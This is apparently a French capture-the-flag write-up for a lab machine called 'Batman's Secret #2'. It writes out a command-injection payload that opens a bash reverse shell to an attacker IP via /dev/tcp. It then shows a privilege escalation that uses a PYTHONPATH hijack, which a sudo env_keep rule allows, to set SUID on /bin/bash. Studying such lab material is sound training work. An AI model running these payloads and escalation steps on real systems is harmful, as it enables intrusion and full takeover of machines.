> ![Batman's Secret #2](/screenshots/batmans_secret_2/batmans_secret_2.png)

# Challenge Batman's Secret #2

**Difficulté :** Medium
**Objectif :** récupérer `root.txt`
**Catégorie :** Injection
**Point de départ :** shell obtenu en tant que `bruce` (via injection de commande, [obtenu Batman's Secret #1](/injection/batmans_secret.md))

## Techniques utilisées

- Reverse shell (établissement d'une connexion inversée depuis la
  cible)
- Énumération locale (sudo, code source de scripts autorisés)
- Détournement de variable d'environnement `PYTHONPATH` conservée par
  sudo (`env_keep`)
- Hijacking de module Python (faux module chargé en priorité)
- Élévation de privilèges via bit SUID sur `/bin/bash`

## Outils utilisés

- **nc (Netcat)** - connexion au service, listener et reverse shell
- **sudo -l** - énumération des droits sudo
- **python3** - exécution du script autorisé, vecteur de l'exploitation
- **find** - localisation du flag

## Étapes réalisées

### 1. Connexion au VPN

```
sudo openvpn --config NOMVPN.ovpn
```

Laisser ce terminal ouvert tant que le VPN doit rester actif.

### 2. Environnement Exegol

```
exegol start NOMCHOISI
```

Connaître sa propre IP VPN, nécessaire pour recevoir la connexion
retour du reverse shell :

```
ip a | grep tun0
```

- `ip a` : affiche la configuration de toutes les interfaces réseau.
- `grep tun0` : filtre sur l'interface `tun0`, celle créée par OpenVPN, pour n'afficher que l'IP attribuée sur le réseau du lab.

### 3. Préparation du reverse shell

Un reverse shell implique deux rôles distincts qui doivent tourner en même temps :

1. **Le rôle listener** : la machine attaquante attend qu'une connexion arrive.
2. **Le rôle trigger** : la machine cible est amenée à initier elle-même une connexion vers l'attaquant et à lui envoyer un shell.

#### a. Préparer un listener sur la machine attaquante

Dans un premier terminal, lancer un listener Netcat :

```
nc -lvnp 4444
```

- `-l` : mode listen (écoute).
- `-v` : verbeux (affiche les événements de connexion).
- `-n` : pas de résolution DNS.
- `-p 4444` : port d'écoute (un autre port peut être choisi si besoin).

Ce terminal reste ouvert, en attente d'une connexion entrante.

#### b. Se connecter au service, dans un second terminal

```
nc -nv IP 3000
```

Identification auprès du service ("Gotham Hotline", vu dans Batman's Secret #1) :

```
G0th4mN33dsTh3B4t!
```

#### c. Injecter le payload de reverse shell

Réutilisation de la faille d'injection de commande identifiée dans Batman's Secret #1, cette fois avec un payload de reverse shell plutôt qu'une simple commande de test :

```
test; bash -i >& /dev/tcp/10.8.0.127/4444 0>&1 #
```

- `test` : préfixe arbitraire, la faille exécute tout ce qui suit un séparateur de commande.
- `; bash -i >& /dev/tcp/10.8.0.127/4444 0>&1` : lance un shell bash interactif (`-i`), dont les entrées/sorties/erreurs sont redirigées vers une connexion réseau TCP ouverte vers l'IP et le port du listener préparé à l'étape précédente. 
Ce mécanisme qui matérialise le retour du shell vers l'attaquant.
- `#` : commente le reste de la ligne originale du script, permet d'éviter toute erreur de syntaxe liée à ce qui suivait normalement la commande injectée.

Le listener ouvert en écoute sur le port 4444 (`nc -lvnp 4444`) reçoit alors la connexion entrante et fournit un shell interactif sur la machine cible, sous l'utilisateur `bruce`.

> ![Payload Reverse](/screenshots/batmans_secret_2/payload_reverse_1.png)

### 4. Énumération des droits sudo

```
sudo -l
```

> ![Sudo Bruce](/screenshots/batmans_secret_2/sudo_l_bruce.png)

Vérification du code source du script Python autorisé en sudo :

```
cat /opt/scanner/gotham_scanner.py
```

> ![Sudo Bruce](/screenshots/batmans_secret_2/cat_scanner_py.png)

#### `env_keep+=PYTHONPATH`

Quand Python exécute `import re`, il cherche un fichier nommé `re.py` dans une liste de dossiers (`sys.path`), consultés dans un ordre précis. 
De base les dossiers standards du système sont prioritaires. 
Mais si la variable d'environnement `PYTHONPATH` est définie, son contenu est ajouté en priorité dans cette liste de recherche.

Comme la configuration sudo conserve `PYTHONPATH` (au lieu de la nettoyer comme sudo le fait habituellement pour les variables d'environnement), il est possible de :

1. Créer un faux module `re.py` dans un dossier contrôlé (`/tmp`).
2. Y placer du code malveillant.
3. Définir `PYTHONPATH` pour pointer vers ce dossier.
4. Lancer `sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py`.
5. Python va charger ce faux `re.py` au lieu du vrai module système et l'exécuter avec les droits `root`.

### 5. Création du faux module Python
Ce dossier se crée sur la machine cible, dans le shell obtenu via le reverse shell (avec le listener nc -lvnp 4444, sous l'utilisateur bruce).

```
mkdir -p /tmp/evil

```
puis

```
echo 'import os; os.system("chmod +s /bin/bash")' > /tmp/evil/re.py
```
puis pour vérifier que le script s'est bien créé
```
cat /tmp/evil/re.py
```

> ![Faux module Python](/screenshots/batmans_secret_2/fake_module_python.png)

- `mkdir -p /tmp/evil` : crée un dossier de travail contrôlé par l'utilisateur courant.
- `echo '...' > /tmp/evil/re.py` : crée un faux module nommé `re.py`, dont le code s'exécutera dès qu'il sera importé. 
Le code choisi (`os.system("chmod +s /bin/bash")`) ajoute le bit SUID sur `/bin/bash`, ce qui permettra ensuite d'obtenir un shell avec les privilèges du propriétaire du binaire (`root`), simplement en l'exécutant avec l'option adaptée.

### 6. Déclenchement de l'exploitation

```
PYTHONPATH=/tmp/evil sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py
```

> ![Déclenchement](/screenshots/batmans_secret_2/trigger_exploitation.png)

- `PYTHONPATH=/tmp/evil` : définit la variable d'environnement pour cette seule commande, en pointant vers le dossier contenant le faux module.
- `sudo /usr/bin/python3 /opt/scanner/gotham_scanner.py` : exécute le script autorisé en tant que `root`. 
Grâce à `env_keep+=PYTHONPATH`, la variable est conservée par sudo malgré le changement de privilège, et le script, dès qu'il importe le module `re`, charge en réalité le faux `re.py` situé dans `/tmp/evil`, exécuté avec les privilèges de `root`.

### 7. Vérification du bit SUID

```
ls -la /bin/bash
```

> ![Bit suid](/screenshots/batmans_secret_2/bit_suid.png)

Permet de confirmer que le bit SUID a bien été ajouté sur `/bin/bash` (présence du `s` dans les permissions affichées, à la place du `x` habituel sur le propriétaire).

### 8. Obtention d'un shell root

```
/bin/bash -p
```

- `-p` : conserve les privilèges effectifs (SUID) lors du lancement du shell, plutôt que de les abandonner automatiquement comme le ferait bash par défaut par mesure de sécurité.

Vérification du statut obtenu :

```
whoami
id
```

> ![Shell root](/screenshots/batmans_secret_2/shell_root.png)

### 9. Récupération du flag

Localisation du fichier flag :

```
find / -name "root.txt" 2>/dev/null
```
> ![Shell root](/screenshots/batmans_secret_2/find_root.png)


- `-name "root.txt"` : recherche un fichier portant exactement ce nom sur l'ensemble du système.
- `2>/dev/null` : masque les erreurs de permission refusée pendant la recherche.

Lecture du flag :

```
cat /root/root.txt
```
> ![Shell root](/screenshots/batmans_secret_2/cat_root.png)

## Conclusion

L'accès `root` a été obtenu par enchaînement de deux failles :
- Reverse shell exploitant l'injection de commande déjà identifiée dans Batman's Secret #1 (pour obtenir un accès interactif en tant que `bruce`)
- Détournement de la variable d'environnement `PYTHONPATH`, conservée par une règle sudo mal configurée (`env_keep`), permettant de faire charger un faux module Python (`re.py`) par un script autorisé en `root`. 

Ce module malveillant sur le bit SUID sur `/bin/bash`, permettant un shell root stable via `/bin/bash -p`.